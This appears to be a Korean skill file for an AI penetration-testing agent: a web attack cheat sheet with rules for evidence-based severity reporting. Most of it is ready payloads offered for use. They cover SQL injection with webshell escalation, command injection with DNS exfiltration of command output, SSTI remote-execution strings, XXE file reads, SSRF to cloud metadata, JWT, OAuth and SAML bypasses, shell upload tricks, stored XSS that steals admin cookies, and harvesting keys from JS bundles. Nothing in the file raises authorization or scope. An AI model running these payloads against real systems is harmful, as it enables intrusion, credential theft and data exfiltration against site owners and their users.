---
name: web-attack-methods
description: Web 애플리케이션의 인젝션, 인증 우회, 서버 측과 프런트엔드 취약점을 테스트할 때 호출 — SQLi/명령 인젝션/SSTI/XXE/SSRF/XSS/파일 업로드/LFI/역직렬화/JWT/OAuth/SAML/NoSQL의 검증 기법과 우회 목록. 의도가 "인젝션 테스트/권한 우회 테스트/인증 우회/셸 업로드/파일 읽기"와 관련될 때 사용.
tags:
  cwe: [CWE-89, CWE-78, CWE-94, CWE-79, CWE-918, CWE-22, CWE-434, CWE-502, CWE-639, CWE-287]
  attack: [T1190, T1059, T1090]
  class: [sql-injection, command-injection, ssti, xxe, ssrf, xss, file-upload, lfi, auth-bypass]
---

# Web 공격 기법 요약

## 사용 규율

- 먼저 핑거프린트(프레임워크/미들웨어/언어/파라미터 구조)를 확인한 뒤 기법을 고릅니다. **무작정 공략하지 않습니다**.
- 모든 결론에는 실제 요청+응답이 있어야 합니다. `http_probe`로 일괄 생존 확인을 하고 curl로 전체 반향을 얻습니다.
- SQLi에는 바로 재검증할 수 있는 sqlmap 명령을, XSS/SSRF에는 최소 payload와 반향 증거를 첨부합니다.
- 심각도는 증거에 따라 매깁니다. 실제 데이터/명령 반향을 확보해 L3+가 되어야 high/critical로 보고합니다.

## 인젝션

### SQL 인젝션
- 탐지: `'`, `''`, `\`, 숫자 가감(`id=1` → `id=2-1`); 오류/불리언/시간 세 경로로 교차 검증합니다.
- 유형 판단: 숫자형 `1 AND 1=1`, 문자형 `' AND '1'='1`, 괄호형 `') AND ('1'='1`.
- 수동 확인:
  - 불리언: `' AND 1=1-- -` vs `' AND 1=2-- -` 페이지 차이;
  - 시간: `' AND SLEEP(5)-- -`(MySQL)/ `';WAITFOR DELAY '0:0:5'--`(MSSQL)/ `pg_sleep(5)`(PG);
  - 오류: `extractvalue(1,concat(0x7e,version()))`, `updatexml`.
- 자동화(결과의 반향은 반드시 사람이 재검토):
  ```bash
  sqlmap -u "http://target/item?id=1" --batch --level=3 --risk=2 --technique=BEUSTQ
  # 로그인 상태가 있거나 파라미터 위치가 명확할 때:
  sqlmap -u "http://target/api?id=1" --cookie "SESSION=..." -p id --dbms=mysql --current-db --current-user
  # POST JSON(*로 주입 지점 표시):
  sqlmap -u "http://target/api/login" --data '{"username":"a*","password":"b"}' --headers "Content-Type: application/json"
  ```
- 우회: 주석 `/**/`, 대소문자, `%0b`, `+`/`%20` 혼용, `UNION SELECT` 열 수는 `ORDER BY`로 탐색;
  WAF 상황은 문서 끝의 "WAF 우회"를 참조하세요.
- 확대 경로: `FILE` 권한 → OUTFILE webshell; MSSQL → `xp_cmdshell`; PG → `COPY ... PROGRAM`.

### 명령 인젝션
- 페이로드: `; id`, `| id`, `|| id`, `&& id`, `$(id)`, `` `id` ``, `%0a id`;
- 반향이 없을 때: 시간 블라인드 `; sleep 5`, DNS 외부 전송 `; nslookup $(whoami).<oob도메인>`(interactsh 사용);
- 공백 우회: `$IFS`, `${IFS}`, `%09`; 키워드 우회: `c\at /etc/passwd`, `tac`, `nl`, `rev`;
- 결론 증거: 명령 반향 원문(whoami/id/hostname). "의심"으로만 보고하지 않습니다.

### SSTI
- 탐지: `{{7*7}}`(Jinja2/Twig), `${7*7}`(FreeMarker/JSP EL), `#{7*7}`(Ruby), `<%= 7*7 %>`.
- Jinja2 RCE: `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}`;
  FreeMarker: `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`.
- 먼저 "템플릿 엔진 식별 + 표현식 평가 성공"을 보고합니다. RCE는 고위험이므로 전체 명령 반향이 필요합니다.

### XXE
- 기본형: `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>`;
- OOB: `<!ENTITY % p SYSTEM "http://<oob>/x.dtd">%p;`(interactsh로 DNS/HTTP 수신);
- 블라인드 XXE는 DNS만으로 파싱 성공을 증명할 수 있고, 파일 내용 읽기는 L3 증거에 해당합니다.

### NoSQL(Mongo)
- `{"username":{"$ne":null},"password":{"$ne":null}}`, `{"$regex":"^a"}`, `{"$where":"sleep(5000)"}`;
- JSON 요청 본문과 파라미터 오염에 주의합니다(`username[$ne]=` 형태).

## 인증과 권한 부여

- 인증 우회: `admin'--`, 예측 가능한 비밀번호 재설정 token, Host 헤더 포이즈닝, X-Forwarded-For로 내부망 위장;
- 권한 우회(IDOR): 객체 ID를 바꿔 수평 권한 우회, `{"role":"admin"}` 대량 할당, 열거 가능한 UUID;
  `auth_request`로 **두 번째 신원**의 대조 요청을 조립하고 `diff_responses`로 응답 본문을 비교합니다;
- JWT: `alg:none`, RS256→HS256 혼동, 약한 키 무차별 대입(`hashcat -m 16500`), `kid` 인젝션, `jku/x5u`가 자체 JWKS를 가리키게 함;
- OAuth/OIDC: `redirect_uri` 부분 문자열/접미사/@ 혼동, `state` 누락(CSRF), PKCE 다운그레이드, `id_token`을 일반 JWT처럼 공략;
- SAML: 서명 래핑(XSW), 서명 제거, 주석 잘림 `admin<!---->@evil.com`;
- 401/403 우회: `/admin/`, `/Admin`, `/%2e/admin`, `/admin;`, `/admin..;/`,
  `X-Original-URL` / `X-Rewrite-URL` / `X-Forwarded-For: 127.0.0.1`.

## 서버 측

- LFI: `../../../etc/passwd`, `php://filter/convert.base64-encode/resource=index.php`,
  `data://`, `phar://`(역직렬화), 로그 포이즈닝(UA에 `<?php ...?>` 기록 → 로그 포함);
- 파일 업로드: `shell.php.jpg`, `.PHP`, `.php.`, `%00` 잘림(구버전), `.htaccess`로 파싱 변경,
  `GIF89a` 매직 넘버 + 코드. 업로드 성공 후 반드시 실행 반향을 확보해야 하며, 그렇지 않으면 "업로드 가능"으로만 봅니다;
- 역직렬화: Java(ysoserial/CC 체인), PHP(`__wakeup`/`__destruct`), Python pickle,
  .NET(`TypeConfuseDelegate`) — sink를 먼저 찾고 체인을 고르며, gadget을 무작정 시도하지 않습니다;
- Spring 특수 경로: `/actuator` 허용 목록 + `/actuator/../api/...` 순회로 인터셉터 우회;
  `X-HTTP-Method-Override`로 메서드 변경;
- SSRF: `127.0.0.1` 변형(`2130706433`, `[::1]`, `0x7f000001`), `#@`, `nip.io` 해석;
  클라우드 메타데이터 `169.254.169.254` / `metadata.google.internal`; `gopher://`로 Redis/MySQL 공략;
- 역직렬화/템플릿/업로드 류 결론에는 전체 익스플로잇 체인이나 최소 반향이 필요하며, 없으면 medium으로 내립니다.

## 프런트엔드

- XSS: HTML/속성/JS 문맥별로 각각 구성합니다. DOM XSS는 `innerHTML`/`document.write`/`eval`을 확인합니다;
- 저장형 XSS(고객센터/티켓/IM): 메시지가 WebSocket/STOMP를 거쳐 agent 패널로 들어가 `innerHTML`로 렌더링 →
  **관리자 브라우저**에서 실행. payload 목표는 `document.cookie`, `localStorage` token이며 외부 전송에는 interactsh를 씁니다;
- CSP 우회: JSONP 엔드포인트, AngularJS CDN 허용 목록, `base-uri` 누락;
- 프런트엔드 유출: sourcemap(`.js.map`), 하드코딩된 키/AK/SK, 내부 API 주소, 테스트 환경 도메인 —
  즉시 fact로 기록하고(자격 증명 전문) 이후 테스트에 포함합니다.

## WAF / CDN 우회 요점

- 인코딩 계층: URL 이중 인코딩, Unicode, `%0b`, 청크 전송, 대소문자/주석;
- 의미 계층: 등가 함수 치환(`SLEEP`→`BENCHMARK`), 동의 파라미터, JSON 중첩;
- 인프라 계층: 원본 서버 IP 유출(과거 DNS, 인증서, 서브도메인), CDN이 덮지 않는 포트(`8080/8443`),
  `X-Forwarded-Host` 변경;
- WAF 차단이 확인되면(403 페이지 특징 등) → "차단 메커니즘+우회 가능성"을 기록하고, 보고서에서 취약점으로 다루지 않습니다.

## 저장과 심각도 상향

- 확인 지점마다 `record_fact`(요청/응답 핵심 줄 포함). 영향을 확인하면 `report_finding`을 하고 트래픽 증거를 연결합니다;
- 같은 파라미터에 여러 기법이 실패하면 → 부정 결과를 fact로 기록해 중복 시도를 막습니다;
- 심각도를 올리려면 "실제 영향"을 제시해야 합니다: 명령 반향, 파일 내용, 권한 우회로 읽은 타인 데이터.
  오류/지연만 있으면 → 최대 medium이며 악용 조건을 명시합니다.

## 프런트엔드 빌드 산출물 유출(SPA/Vue/React)

- sourcemap 유출: `//# sourceMappingURL=x.js.map` → `.map` 다운로드 → `sourcesContent`
  = 원본 소스 전문(컴포넌트/API/키). 플랫폼 도구 **`js_audit`**이 전체 과정을 한 번에 처리합니다(
  api-recon의 같은 이름 절 참조). 수동으로는 `curl -s <js>` 끝에서 힌트를 찾고 → `curl <js>.map | jq -r '.sources[]'`.
- chunk API 추출: bundle 안의 `"/prod-api/..."`, `baseURL`, `axios.create`,
  vue-router `path:"/..."`를 모두 뽑아 API 목록으로 씁니다(비공개 API = 새 공격면).
- 키 스캔: `LTAI`(알리바바 클라우드 AK), `AKIA`(AWS), `-----BEGIN PRIVATE KEY`,
  `eyJ`(JWT), `accessKey/secretKey/appSecret` 키-값 쌍 — 적중하고 실제로 호출되면 = critical.
- 등급: 순수 소스 구조 복원 = high(CWE-540). 사용 가능한 키/비공개 API 포함 = 영향에 따라 critical.
